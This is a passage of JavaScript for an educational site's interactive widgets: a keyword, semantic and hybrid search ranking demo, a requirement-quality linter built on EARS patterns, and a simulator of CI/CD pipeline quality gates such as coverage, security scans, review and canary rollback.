      chunks.forEach(function (c, i) { c.bm = bm[i]; c.sem = aiCosine(qc, aiConcepts(c.terms)); });
      var byBm = chunks.filter(function (c) { return c.bm.score > 0; }).sort(function (a, b) { return b.bm.score - a.bm.score || a.i - b.i; }).map(function (c) { return c.i; });
      var bySem = chunks.filter(function (c) { return c.sem > 0; }).sort(function (a, b) { return b.sem - a.sem || a.i - b.i; }).map(function (c) { return c.i; });
      var fused = aiRrf([byBm, bySem], 60);
      if (fused.length) hits = [fused[0].d];
      function li(i, extra, how) { var c = chunks[i]; return '<li><strong>Chunk ' + (i + 1) + '</strong> ' + extra + '<br><span class="play-hint">' + snippet(c, qt, how) + '</span></li>'; }
      if (!qt.length) {
        res.innerHTML = '';
        say.className = 'play-result'; say.textContent = q.trim() ? 'Every word in that query is a stop word; try a more specific query.' : 'Type a query or pick one above to see which chunks keyword, semantic and hybrid search would return.';
      } else {
        res.innerHTML =
          '<div class="play-col"><p class="play-col-title">Keyword (BM25)</p><ol class="pg-ai-rank">' + (byBm.slice(0, 3).map(function (i, r) {
            return li(i, aiN(chunks[i].bm.score, 2) + (r === 0 ? '<br><small>' + chunks[i].bm.parts.map(function (p) { return esc(p[0]) + ' ' + aiN(p[1], 2); }).join(' + ') + '</small>' : ''), 'word');
          }).join('') || '<li class="miss">No chunk contains a query word</li>') + '</ol></div>' +
          '<div class="play-col"><p class="play-col-title">Semantic (toy)</p><ol class="pg-ai-rank">' + (bySem.slice(0, 3).map(function (i) { return li(i, 'similarity ' + aiN(chunks[i].sem, 2), 'concept'); }).join('') || '<li class="miss">Nothing related</li>') + '</ol></div>' +
          '<div class="play-col"><p class="play-col-title">Hybrid (RRF, k = 60)</p><ol class="pg-ai-rank">' + (fused.slice(0, 3).map(function (x) {
            var parts = x.ranks.map(function (r) { return r ? '1/(60+' + r + ')' : null; }).filter(Boolean);
            return li(x.d, aiN(x.s, 4) + '<br><small>' + parts.join(' + ') + (x.ranks[0] ? '' : ', keyword missed it') + (x.ranks[1] ? '' : ', semantic missed it') + '</small>', 'concept');
          }).join('') || '<li class="miss">No results</li>') + '</ol></div>';
        var msg = '', b0 = byBm[0], s0b = bySem[0];
        if (b0 == null && s0b == null) msg = 'No chunk shares a word or a synonym with the query.';
        else {
          if (b0 != null) msg += 'Keyword search ranks chunk ' + (b0 + 1) + ' first, because it contains ' + chunks[b0].bm.parts.map(function (p) { return '\u201c' + p[0] + '\u201d'; }).join(' and ') + ' (rarer words score more). ';
          else msg += 'Keyword search finds nothing: no chunk contains these exact words. ';
          if (s0b != null && s0b !== b0) msg += 'The toy semantic score prefers chunk ' + (s0b + 1) + ', which matches the meaning through synonyms rather than the exact words. ';
          else if (s0b != null) msg += 'The toy semantic score agrees. ';
          msg += 'Fusing the two rankings, chunk ' + (fused[0].d + 1) + ' comes first with ' + aiN(fused[0].s, 4) + '.';
          if (chunks[fused[0].d].path) msg += ' Its heading path, \u201c' + chunks[fused[0].d].path + '\u201d, was searched along with its text.';
        }
        say.className = 'play-result'; say.textContent = msg;
      }
      renderDoc(hits);
    }
    function snippet(c, qt, how) { // about 70 characters around the first matching word, which is marked
      var want = Object.create(null), re = /[A-Za-z0-9']+/g, m, hit = null;
      qt.forEach(function (t) { want[how === 'word' ? t : (AI_SYN[t] || t)] = 1; });
      while ((m = re.exec(c.text))) {
        var t = aiStem(m[0].toLowerCase().replace(/'s$/, ''));
        if (want[how === 'word' ? t : (AI_SYN[t] || t)]) { hit = m; break; }
      }
      if (!hit) return esc(preview(c, 70));
      var a = Math.max(0, hit.index - 30), b = Math.min(c.text.length, hit.index + hit[0].length + 40);
      return (a ? '\u2026' : '') + esc(c.text.slice(a, hit.index).replace(/\s+/g, ' ')) + '<mark>' + esc(hit[0]) + '</mark>' + esc(c.text.slice(hit.index + hit[0].length, b).replace(/\s+/g, ' ')) + (b < c.text.length ? '\u2026' : '');
    }
    function preview(c, n) { var t = c.text.replace(/\s+/g, ' ').trim(); return t.length > n ? t.slice(0, n - 1) + '\u2026' : t; }
    function renderDoc(hits) {
      var pts = [0, text.length];
      chunks.forEach(function (c) { pts.push(c.s, c.e); });
      pts = pts.filter(function (v, i, a) { return a.indexOf(v) === i; }).sort(function (a, b) { return a - b; });
      var html = '', starts = Object.create(null);
      chunks.forEach(function (c) { if (!(c.s in starts)) starts[c.s] = c.i; });
      for (var k = 0; k + 1 < pts.length; k++) {
        var a = pts[k], b = pts[k + 1], cov = chunks.filter(function (c) { return c.s <= a && c.e >= b; });
        if (a in starts) html += '<sup class="pg-ai-cn' + (hits.indexOf(starts[a]) >= 0 ? ' hit' : '') + '">' + (starts[a] + 1) + '</sup>';
        var seg = esc(text.slice(a, b));
        if (!cov.length) html += seg;
        else html += '<span class="pg-ai-ck ' + (cov.length > 1 ? 'ov' : 'c' + (cov[0].i % 2)) + (cov.some(function (c) { return hits.indexOf(c.i) >= 0; }) ? ' hit' : '') + '">' + seg + '</span>';
      }
      $('[data-o=doc]', box).innerHTML = html;
      $('[data-o=list]', box).innerHTML = chunks.map(function (c) {
        var len = c.e - c.s;
        return '<li class="' + (hits.indexOf(c.i) >= 0 ? 'hit' : '') + '"><strong>' + (c.i + 1) + '.</strong> ' + aiInt(len) + ' chars, ' + c.words + ' words, \u2248' + Math.ceil(len / 4) + ' tokens' +
          (c.path ? '<br><small>' + esc(c.path) + '</small>' : '') + '<br><span class="play-hint">' + esc(preview(c, 60)) + '</span></li>';
      }).join('');
    }
    f('doc').value = AI_DOC;
    f('q').value = opt(box, 'query', QS[0]);
    setSlider();
    f('strat').addEventListener('change', function () { setSlider(); chunk(); });
    f('size').addEventListener('input', chunk);
    f('ov').addEventListener('input', chunk);
    f('doc').addEventListener('input', debounce(chunk, 300));
    f('q').addEventListener('input', debounce(search, 200));
    $('[data-a=sample]', box).addEventListener('click', function () { f('doc').value = AI_DOC; chunk(); });
    $all('[data-q]', box).forEach(function (b) { b.addEventListener('click', function () { f('q').value = b.getAttribute('data-q'); search(); }); });
    chunk();
  };

  /* ==========================================================================
     Software Lifecycle track: reqlint (requirement quality checker) and
     gatesim (pipeline quality gate simulator)
     ========================================================================== */
  var LC_REQ_PRESETS = {
    bad: ['Weak requirements', [
      'CC-01 The pickup page should be fast and user-friendly.',
      'CC-02 The system shall send the pickup code and refund the customer if needed.',
      'CC-03 Pickup points shall be displayed as appropriate.',
      'CC-04 The pickup service shall be highly available.',
      'CC-05 Customers can choose a locker or a store etc.',
      'CC-06 The pickup code shall be secure and easy to use.'
    ]],
    mixed: ['A mixed draft', [
      'CC-FR-001 The checkout shall display up to 10 pickup points nearest to the delivery postcode, sorted by distance.',
      'CC-FR-002 When the customer selects a pickup point, the checkout should quickly show the collection date.',
      'CC-FR-004 When a parcel is scanned in at the pickup point, the system shall send the customer a pickup code by email and push notification within 5 minutes.',
      'CC-FR-006 If a parcel is not collected, the system shall return it to the warehouse and/or refund the customer.',
      'CC-NFR-001 Pickup point search shall be fast under load.',
      'CC-NFR-004 The pickup point selector shall meet WCAG 2.2 level AA.',
      'CC-UR-01 As a customer, I want to choose a pickup point near me at checkout, so that I can collect my order when it suits me.'
    ]],
    good: ['Baselined requirements', [
      'CC-FR-001 The checkout shall display up to 10 pickup points nearest to the delivery postcode, sorted by distance.',
      'CC-FR-002 When the customer selects a pickup point, the checkout shall show the earliest collection date.',
      'CC-FR-003 If a pickup point has no free capacity on the expected arrival date, then the checkout shall not offer it.',
      'CC-FR-005 While a parcel is awaiting collection, the system shall hold it for 7 days.',
      'CC-FR-007 Where an order contains age-restricted items, the system shall require an ID check at collection.',
      'CC-NFR-001 Pickup point search shall respond within 300 ms at the 95th percentile at 200 requests per second.',
      'CC-NFR-002 pickup-api shall be available 99.9% of each calendar month.'
    ]]
  };
  var LC_WEAK = [
    ['fast', 'say how fast: "within 300 ms at the 95th percentile"'], ['quick', 'give a time limit'], ['quickly', 'give a time limit'],
    ['slow', 'give a measurable limit'], ['user-friendly', 'name a usability measure: "a first-time customer completes it in under 2 minutes without help"'],
    ['easy', 'name a usability measure or remove it'], ['easily', 'name a usability measure or remove it'], ['simple', 'say what makes it simple, or remove it'],
    ['intuitive', 'replace with a usability test result'], ['flexible', 'say which change must be possible and how fast'], ['robust', 'say which failures it must survive'],
    ['efficient', 'give a resource or time budget'], ['efficiently', 'give a resource or time budget'], ['adequate', 'state the threshold'],
    ['appropriate', 'say exactly when or what'], ['as appropriate', 'say exactly when or what'], ['as needed', 'state the condition'], ['if needed', 'state the condition'],
    ['if possible', 'decide: either it is required or it is not'], ['where possible', 'decide: either it is required or it is not'],
    ['approximately', 'give a tolerance: "300 ms plus or minus 10%"'], ['about', 'give an exact value or a tolerance'], ['around', 'give an exact value or a tolerance'],
    ['several', 'give a number'], ['some', 'give a number or a list'], ['many', 'give a number'], ['few', 'give a number'], ['various', 'list them'],
    ['minimal', 'give a maximum value'], ['optimal', 'state the measure and the target'], ['optimise', 'state the measure and the target'], ['optimize', 'state the measure and the target'],
    ['seamless', 'describe the behaviour you can test'], ['highly', 'give the number: "99.9% of each calendar month"'], ['secure', 'name the threat and the control, or cite a security standard'],
    ['scalable', 'give the load it must handle'], ['reliable', 'give an availability or error-rate target'], ['modern', 'remove it or name the standard'],
    ['state-of-the-art', 'remove it or name the standard'], ['best', 'state the measure'], ['better', 'state the measure and the baseline'], ['sufficient', 'state the threshold'],
    ['reasonable', 'state the threshold'], ['normal', 'define normal: which load, which data'], ['etc', 'list every item: "etc." hides scope'],
    ['and so on', 'list every item'], ['tbd', 'resolve it before the baseline (G2)'], ['tbc', 'resolve it before the baseline (G2)'], ['support', 'say what the system does: display, store, accept, reject'],
    ['handle', 'say what the system does in that case'], ['user friendly', 'name a usability measure']
  ];
  var LC_NFR = /\b(respond|response|latency|performance|perform|available|availability|uptime|secure|security|scal\w*|load|concurrent|throughput|accessib\w*|usab\w*|reliab\w*|fast|quick\w*|slow|highly)\b/i;
  var LC_MEASURE = /\d+(\.\d+)?\s*(ms|milliseconds?|s\b|seconds?|minutes?|hours?|days?|working days|%|percent|requests?|rps|users|characters|level\s+aa?a?|th percentile)|\bwcag\s*\d|\blevel\s+aa?a?\b/i;
  var LC_VERBS = '(send|display|show|store|return|refund|notify|create|delete|update|log|record|allow|reject|hold|issue|book|calculate|validate|require|offer|email|cancel|print|label)';

  function lcEars(t) {
    var s = t.toLowerCase();
    if (/^as an? [^,]+,?\s+i want\b/.test(s)) return ['story', 'User story'];
    var lead = s.match(/^(where|while|when|if)\b/), clauses = (s.match(/(^|,\s*)(where|while|when|if)\b/g) || []).length;
    if (!/\bshall\b/.test(s)) return ['free', 'Not EARS'];
    if (lead && clauses > 1) return ['complex', 'Complex'];
    if (!lead) return /^[^,]{2,80}?\bshall\b/.test(s) ? ['ubiquitous', 'Ubiquitous'] : ['free', 'Not EARS'];
    return { where: ['optional', 'Optional feature'], while: ['state', 'State-driven'], when: ['event', 'Event-driven'], 'if': ['unwanted', 'Unwanted behaviour'] }[lead[1]];
  }
  function lcLint(line) {
    var raw = line.trim(), id = '', text = raw, m = raw.match(/^([A-Z][A-Z0-9]*(?:[-_][A-Z0-9]+)*[-_]?\d+)\s*[:.\u2013-]?\s+(.+)$/);
    if (m) { id = m[1]; text = m[2]; }
    var low = ' ' + text.toLowerCase().replace(/[.,;:!?()"]/g, ' ') + ' ', issues = [], weakFound = [];
    var ears = lcEars(text);
    function add(sev, msg) { issues.push([sev, msg]); }
    if (ears[0] === 'story') {
      if (!/\bso that\b/i.test(text)) add('warn', 'User story without "so that": say why the user wants it.');
      add('info', 'A user story is a placeholder for a conversation. Add acceptance criteria or derive "shall" requirements before the baseline.');
    } else {
      var modal = text.match(/\b(should|may|might|could|can|will|must)\b/i);
      if (!/\bshall\b/i.test(text)) add('err', modal ? '"' + modal[1].toLowerCase() + '" is not an obligation: write "shall" so it is clear the requirement is mandatory.' : 'No "shall": state it as an obligation, for example "The checkout shall ...".');
      var shalls = (text.match(/\bshall\b/gi) || []).length;
      if (shalls > 1) add('err', 'Two "shall"s: this is two requirements in one. Split it so each can be traced and tested on its own.');
      if (/\band\/or\b/i.test(text)) add('err', '"and/or" is ambiguous: decide whether both, either or one of them is required.');
      else {
        var after = text.split(/\bshall\b/i)[1] || '';
        if (new RegExp('\\band\\s+(the\\s+)?' + LC_VERBS + '\\b', 'i').test(after)) add('warn', 'Two actions joined by "and": consider two requirements, each with its own test.');
        if (new RegExp('\\bor\\s+(the\\s+)?' + LC_VERBS + '\\b', 'i').test(after)) add('warn', 'Alternatives joined by "or": say which one, or when each applies.');
      }
      if (ears[0] === 'unwanted' && !/,\s*then\b/i.test(text)) add('warn', 'EARS unwanted behaviour reads "If <trigger>, then the <system> shall <response>": add "then".');
      if (ears[0] === 'free') add('warn', 'Does not follow an EARS pattern. Start with "The <system> shall", "When", "While", "If ..., then" or "Where".');
      if (/\bshall\s+be\s+\w+(ed|en)\b(?!\s+by\b)/i.test(text)) add('info', 'Passive voice: name the system or actor that is responsible.');
    }
    LC_WEAK.forEach(function (w) {
      var re = new RegExp('(^|\\s)' + w[0].replace(/[-/]/g, '\\$&') + '(\\s|$)');
      if (re.test(low) && weakFound.every(function (f) { return f.indexOf(w[0]) === -1 && w[0].indexOf(f) === -1; })) {
        weakFound.push(w[0]); add('warn', 'Weak word "' + w[0] + '": ' + w[1] + '.');
      }
    });
    if (ears[0] !== 'story' && LC_NFR.test(text) && !LC_MEASURE.test(text)) add('err', 'Quality requirement without a measurable value: add a number and a unit (ms, %, requests per second, days, a WCAG level) so it can be tested.');
    if (ears[0] !== 'story' && /\bshall\b/i.test(text) && /\b(it|they|this)\b/i.test(text.split(/\bshall\b/i)[0].split(',').pop())) add('info', 'Pronoun as the subject: name the system or actor explicitly.');
    var words = text.split(/\s+/).length;
    if (words > 40) add('warn', 'Long requirement (' + words + ' words): long sentences usually hide several requirements.');
    if (/\b(always|never)\b/i.test(text)) add('info', '"always" or "never": confirm it is meant literally and can be tested.');
    var score = 100;
    issues.forEach(function (i) { score -= i[0] === 'err' ? 25 : i[0] === 'warn' ? 10 : 3; });
    var marked = esc(text);
    weakFound.forEach(function (w) {
      marked = marked.replace(new RegExp('(^|[^A-Za-z-])(' + w.replace(/[-/]/g, '\\$&') + ')(?=[^A-Za-z-]|$)', 'gi'), '$1<mark class="lc-weak">$2</mark>');
    });
    return { id: id, text: text, html: marked, ears: ears, issues: issues, score: Math.max(0, score) };
  }

  PLAY.reqlint = function (box) {
    var start = opt(box, 'preset', 'bad');
    if (!LC_REQ_PRESETS[start]) start = 'bad';
    frame(box, 'Requirement quality checker', '' +
      '<div class="db-presets">' + Object.keys(LC_REQ_PRESETS).map(function (k) {
        return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="' + (k === start) + '">' + esc(LC_REQ_PRESETS[k][0]) + '</button>';
      }).join('') + '</div>' +
      '<label class="play-label" for="' + id('rl') + '">Requirements, one per line (an ID such as CC-FR-001 at the start is optional)</label>' +
      '<textarea class="play-input code lc-req-input" rows="7" spellcheck="false" data-f="reqs" id="pg-rl-' + uid + '"></textarea>' +
      '<p class="play-result" data-o="sum"></p>' +
      '<ol class="lc-req-list" data-o="list"></ol>' +
      '<p class="play-msg">The checks follow the requirement-quality rules in ISO/IEC/IEEE 29148 and the EARS patterns (ubiquitous, event-driven, state-driven, unwanted behaviour, optional feature, complex). They are heuristics: a clean score means the wording is testable, not that the requirement is right. Errors cost 25 points, warnings 10, notes 3.</p>');
    var ta = $('[data-f=reqs]', box);
    function run() {
      var lines = ta.value.split('\n').filter(function (l) { return l.trim(); });
      var res = lines.map(lcLint), clean = 0, errs = 0, warns = 0;
      res.forEach(function (r) {
        var e = r.issues.filter(function (i) { return i[0] === 'err'; }).length, w = r.issues.filter(function (i) { return i[0] === 'warn'; }).length;
        if (e) errs++; else if (w) warns++; else clean++;
      });
      var sum = $('[data-o=sum]', box);
      sum.className = 'play-result' + (errs ? ' bad' : warns ? '' : ' ok');
      sum.innerHTML = res.length ? '<strong>' + res.length + ' requirement' + (res.length === 1 ? '' : 's') + ':</strong> ' + clean + ' ready to baseline, ' + warns + ' with warnings, ' + errs + ' with errors. ' +
        (errs || warns ? 'Fix the errors before the requirements baseline (G2).' : 'This set is worded well enough to baseline at G2.') : '';
      $('[data-o=list]', box).innerHTML = res.map(function (r) {
        var cls = r.score >= 90 ? 'ok' : r.score >= 60 ? 'mid' : 'bad';
        return '<li class="lc-req ' + cls + '"><div class="lc-req-head">' + (r.id ? '<code>' + esc(r.id) + '</code>' : '') +
          '<span class="lc-badge ears-' + r.ears[0] + '">' + esc(r.ears[1]) + '</span><span class="lc-score">' + r.score + '/100</span></div>' +
          '<p class="lc-req-text">' + r.html + '</p>' +
          (r.issues.length ? '<ul class="lc-issues">' + r.issues.map(function (i) {
            return '<li class="' + i[0] + '"><strong>' + (i[0] === 'err' ? 'Error' : i[0] === 'warn' ? 'Warning' : 'Note') + '</strong> ' + esc(i[1]) + '</li>';
          }).join('') + '</ul>' : '<p class="lc-clean">No problems found: singular, verifiable and in an EARS pattern.</p>') + '</li>';
      }).join('');
    }
    function load(k) {
      ta.value = LC_REQ_PRESETS[k][1].join('\n');
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { load(b.getAttribute('data-p')); }); });
    ta.addEventListener('input', debounce(function () {
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); });
      run();
    }, 200));
    load(start);
  };

  var LC_GATE_PRESETS = {
    clean: ['Clean change', { tests: 0, cov: 86, vulns: 0, secret: false, reviews: 1, type: 'normal', err: 0.3, p95: 240 }],
    coverage: ['Low coverage', { tests: 0, cov: 72, vulns: 0, secret: false, reviews: 1, type: 'normal', err: 0.3, p95: 240 }],
    vuln: ['Critical vulnerability', { tests: 0, cov: 88, vulns: 1, secret: false, reviews: 1, type: 'normal', err: 0.3, p95: 240 }],
    canary: ['Bad canary', { tests: 0, cov: 84, vulns: 0, secret: false, reviews: 2, type: 'normal', err: 2.4, p95: 410 }],
    emergency: ['Emergency fix', { tests: 0, cov: 61, vulns: 0, secret: false, reviews: 1, type: 'emergency', err: 0.4, p95: 250 }]
  };
  PLAY.gatesim = function (box) {
    var start = opt(box, 'preset', 'clean');
    if (!LC_GATE_PRESETS[start]) start = 'clean';
    frame(box, 'Pipeline quality gate simulator', '' +
      '<div class="db-presets">' + Object.keys(LC_GATE_PRESETS).map(function (k) {
        return '<button type="button" class="play-btn ghost sm" data-p="' + k + '" aria-pressed="' + (k === start) + '">' + esc(LC_GATE_PRESETS[k][0]) + '</button>';
      }).join('') + '</div>' +
      '<div class="sd-grid">' +
        '<label class="play-mini">Failing unit tests <input class="play-input num" type="number" min="0" step="1" data-f="tests"></label>' +
        '<label class="play-mini">Coverage on new code (%) <input class="play-input num" type="number" min="0" max="100" step="1" data-f="cov"></label>' +
        '<label class="play-mini">New critical or high vulnerabilities <input class="play-input num" type="number" min="0" step="1" data-f="vulns"></label>' +
        '<label class="play-mini">Code owner approvals <input class="play-input num" type="number" min="0" max="5" step="1" data-f="reviews"></label>' +
        '<label class="play-mini">Change type <select class="play-select" data-f="type"><option value="standard">Standard (pre-approved)</option><option value="normal">Normal</option><option value="emergency">Emergency</option></select></label>' +
        '<label class="play-mini">Canary error rate (%) <input class="play-input num" type="number" min="0" step="0.1" data-f="err"></label>' +
        '<label class="play-mini">Canary p95 latency (ms) <input class="play-input num" type="number" min="0" step="10" data-f="p95"></label>' +
        '<label class="play-mini lc-check"><span>Secret found in the diff</span><input type="checkbox" data-f="secret"></label>' +
      '</div>' +
      '<svg class="ld-chart lc-pipe" viewBox="0 0 720 150" role="img" aria-label="The change moving through the pipeline gates" data-o="pipe"></svg>' +
      '<p class="play-result" data-o="res"></p>' +
      '<table class="play-table lc-gates"><thead><tr><th>Gate</th><th>Rule</th><th>Result</th><th>Why, and what unblocks it</th></tr></thead><tbody data-o="rows"></tbody></table>' +
      '<p class="play-msg">The rules mirror the shop\'s pipeline for <code>pickup-api</code>: tests must pass, at least 80% coverage on new code, no new critical or high vulnerabilities or secrets, one code-owner approval, and an automated canary that compares the new version with the baseline (error rate 0.3%, p95 budget 300 ms). An emergency change keeps the safety gates but turns coverage into a warning and asks for a review afterwards. Real pipelines use the same idea with more checks.</p>');
    var F = {};
    ['tests', 'cov', 'vulns', 'reviews', 'type', 'err', 'p95', 'secret'].forEach(function (k) { F[k] = $('[data-f=' + k + ']', box); });
    function num(k) { var v = parseFloat(F[k].value); return isFinite(v) ? v : 0; }
    function set(p) {
      Object.keys(p).forEach(function (k) { if (k === 'secret') F[k].checked = p[k]; else F[k].value = p[k]; });
    }
    function run() {
      var tests = num('tests'), cov = num('cov'), vulns = num('vulns'), reviews = num('reviews'), type = F.type.value, err = num('err'), p95 = num('p95'), secret = F.secret.checked;
      var emerg = type === 'emergency', G = [];
      function g(name, short, rule, ok, warn, why, fix) { G.push({ name: name, short: short, rule: rule, st: ok ? (warn ? 'warn' : 'pass') : 'fail', why: why, fix: fix }); }
      g('Build, lint and unit tests', 'Tests', 'Build succeeds, lint clean, 0 failing tests', tests === 0, false,
        tests ? tests + ' unit test' + (tests === 1 ? '' : 's') + ' failing.' : 'All tests pass.', 'Fix the code or the test, then push again.');
      var covOk = cov >= 80 || emerg;
      g('Coverage on new code', 'Coverage', 'At least 80% of new lines covered', covOk, emerg && cov < 80,
        cov >= 80 ? cov + '% of new code is covered.' : emerg ? cov + '% is below 80%, allowed for an emergency change.' : cov + '% of new code is covered, below the 80% threshold.',
        cov >= 80 ? '' : emerg ? 'Open a follow-up ticket to add the missing tests within two working days.' : 'Add tests for the new branches. Old code does not count against you.');
      g('Security scans', 'Security', 'No new critical or high vulnerabilities, no secrets', vulns === 0 && !secret, false,
        (vulns ? vulns + ' new critical or high vulnerabilit' + (vulns === 1 ? 'y' : 'ies') + ' in dependencies or code. ' : '') + (secret ? 'A secret was found in the diff. ' : '') + (!vulns && !secret ? 'SAST, dependency and secret scans are clean.' : ''),
        secret ? 'Remove the secret, rotate it (it is compromised once pushed) and load it from the secret store.' : vulns ? 'Upgrade the dependency or fix the code. A documented, time-limited exception needs the security champion.' : '');
      g('Code owner review', 'Review', 'At least 1 approval from a code owner', reviews >= 1, false,
        reviews >= 1 ? reviews + ' approval' + (reviews === 1 ? '' : 's') + ' from code owners.' : 'No approving review yet.', 'Ask a code owner to review. Small pull requests get reviewed faster.');
      g('Merge queue', 'Merge', 'Tests pass again on top of the latest main', tests === 0, false, tests === 0 ? 'Rebased onto main and re-tested.' : 'Not merged while tests fail.', 'Fix the failing tests.');
      g('Build, sign and scan image', 'Image', 'Image built once, signed, no critical findings', vulns === 0, false, vulns === 0 ? 'Image signed, SBOM attached, scan clean.' : 'The image scan repeats the vulnerability finding.', 'Fix the vulnerability, then rebuild.');
      g('Staging: smoke and contract tests', 'Staging', 'Smoke and contract tests pass in staging', tests === 0, false, 'Deployed to staging. Smoke tests and the Pickup API v2 contract tests pass.', '');
      var chOk = type === 'standard' || reviews >= 1;
      g('Change approval', 'Change', type === 'standard' ? 'Standard change: pre-approved' : type === 'emergency' ? 'Emergency: 1 approval, review afterwards' : 'Normal change: peer review plus automated record', chOk, emerg,
        type === 'standard' ? 'Pre-approved change type, recorded automatically.' : emerg ? 'Emergency change approved by one person. A review is due within two working days.' : reviews >= 1 ? 'Peer-reviewed. The change record was created by the pipeline.' : 'No approval recorded.',
        emerg ? 'Hold the post-change review and add the missing tests.' : 'Get a code owner approval.');
      var errOk = err <= 1 && err <= 0.3 + 0.5, latOk = p95 <= 300, near = (err > 0.6 || p95 > 270);
      g('Production canary analysis', 'Canary', 'Error rate at most 0.5 points above baseline (0.3%), p95 at most 300 ms', errOk && latOk, near && errOk && latOk,
        'Canary: ' + err + '% errors (baseline 0.3%), p95 ' + p95 + ' ms (budget 300 ms).' + (!errOk || !latOk ? ' Automatic rollback.' : near ? ' Close to the limit: the rollout continues more slowly.' : ' Promoted to 25%, then 100%.'),
        !errOk || !latOk ? 'Roll back, look at the canary\'s logs and traces, fix and release again.' : '');
      var blockedAt = -1;
      G.forEach(function (x, i) { if (blockedAt === -1 && x.st === 'fail') blockedAt = i; });
      G.forEach(function (x, i) { if (blockedAt !== -1 && i > blockedAt) x.st = 'skip'; });
      /* parallel PR gates: the first four run together, so show every failure among them */
      if (blockedAt !== -1 && blockedAt < 4) {
        for (var j = 0; j < 4; j++) {
          var again = [tests === 0, covOk, vulns === 0 && !secret, reviews >= 1][j];
          if (G[j].st === 'skip') G[j].st = again ? (j === 1 && emerg && cov < 80 ? 'warn' : 'pass') : 'fail';
        }
      }
      var W = 72, gap = 6, x0 = 12, svg = '';
      svg += '<path class="k-line" d="M' + x0 + ' 62H' + (x0 + 9 * W + 8 * gap) + '"/>';
      G.forEach(function (x, i) {
        var X = x0 + i * (W + gap), cls = { pass: 'k-pod', warn: 'k-svc', fail: 'k-pod-bad', skip: 'k-ghost' }[x.st];
        svg += '<rect class="' + cls + '" x="' + X + '" y="40" width="' + W + '" height="44" rx="6"/>' +
          '<text class="k-t-sm k-t-b k-t-c" x="' + (X + W / 2) + '" y="66">' + esc(x.short) + '</text>' +
          '<text class="k-t-sm k-t-c' + (x.st === 'fail' ? ' k-t-bad' : x.st === 'pass' ? ' k-t-ok' : '') + '" x="' + (X + W / 2) + '" y="104">' + { pass: 'pass', warn: 'warning', fail: 'blocked', skip: 'not reached' }[x.st] + '</text>';
        if (i < 4) svg += '';
      });
      svg += '<text class="k-t-sm" x="' + x0 + '" y="24">PULL REQUEST GATES (RUN TOGETHER)</text>';
      svg += '<path class="k-line k-dash" d="M' + x0 + ' 30H' + (x0 + 4 * W + 3 * gap) + '"/>';
      svg += '<text class="k-t-sm" x="' + (x0 + 4 * (W + gap)) + '" y="24">AFTER MERGE</text>';
      var stop = blockedAt === -1 ? 8 : blockedAt;
      svg += '<g class="lc-token" style="transform: translateX(' + (x0 + stop * (W + gap) + W / 2) + 'px)"><circle class="' + (blockedAt === -1 ? 'k-dot' : 'k-dot-bad') + '" cx="0" cy="128" r="7"/></g>';
      svg += '<text class="k-t-sm' + (blockedAt === -1 ? ' k-t-ok' : ' k-t-bad') + '" x="' + (blockedAt === -1 ? 708 : x0) + '" y="146"' + (blockedAt === -1 ? ' text-anchor="end"' : '') + '>' +
        (blockedAt === -1 ? 'in production for every customer' : 'the change stops at: ' + esc(G[blockedAt].name)) + '</text>';
      $('[data-o=pipe]', box).innerHTML = svg;
      $('[data-o=rows]', box).innerHTML = G.map(function (x) {
        return '<tr class="lc-g-' + x.st + '"><td>' + esc(x.name) + '</td><td>' + esc(x.rule) + '</td><td>' + { pass: 'Pass', warn: 'Warning', fail: 'Blocked', skip: 'Not reached' }[x.st] + '</td><td>' + esc(x.st === 'skip' ? 'An earlier gate stopped the change.' : x.why) + (x.fix && x.st !== 'pass' && x.st !== 'skip' ? ' <em>' + esc(x.fix) + '</em>' : '') + '</td></tr>';
      }).join('');
      var res = $('[data-o=res]', box), warns = G.filter(function (x) { return x.st === 'warn'; }).length;
      var fails = G.filter(function (x) { return x.st === 'fail'; });
      res.className = 'play-result' + (fails.length ? ' bad' : warns ? '' : ' ok');
      res.innerHTML = blockedAt === 8 ? '<strong>Rolled back.</strong> The new version reached only the canary\'s small slice of production traffic, the automated analysis saw it was worse than the baseline, and the rollout reversed itself before most customers noticed.'
        : fails.length ? '<strong>Blocked.</strong> ' + fails.map(function (x) { return esc(x.name); }).join(', ') + (fails.length > 1 ? ' fail' : ' fails') + '. Nothing after the first blocking gate runs, so the change never reaches customers.'
        : '<strong>Shipped.</strong> Every blocking gate passed' + (warns ? ', with ' + warns + ' warning' + (warns === 1 ? '' : 's') + ' to follow up' : '') + '. Nobody had to stop the line or call a meeting: the gates are automated, so a clean change goes from pull request to production in under an hour.';
    }
    function load(k) {
      set(LC_GATE_PRESETS[k][1]);
      $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', b.getAttribute('data-p') === k ? 'true' : 'false'); });
      run();
    }
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { load(b.getAttribute('data-p')); }); });
    Object.keys(F).forEach(function (k) {
      F[k].addEventListener(k === 'type' || k === 'secret' ? 'change' : 'input', function () {
        $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); });
        run();
      });
    });
    load(start);
  };

  /* ---------- boot ---------- */
  Array.prototype.forEach.call(document.querySelectorAll('.play[data-play]'), function (box) {
    var fn = PLAY[box.getAttribute('data-play')];
    if (!fn || box.classList.contains('is-ready')) return;
    try { fn(box); } catch (e) {
      box.innerHTML = '<p class="play-msg bad">This playground could not start in this browser: ' + esc(e.message) + '</p>';
    }
  });
})();
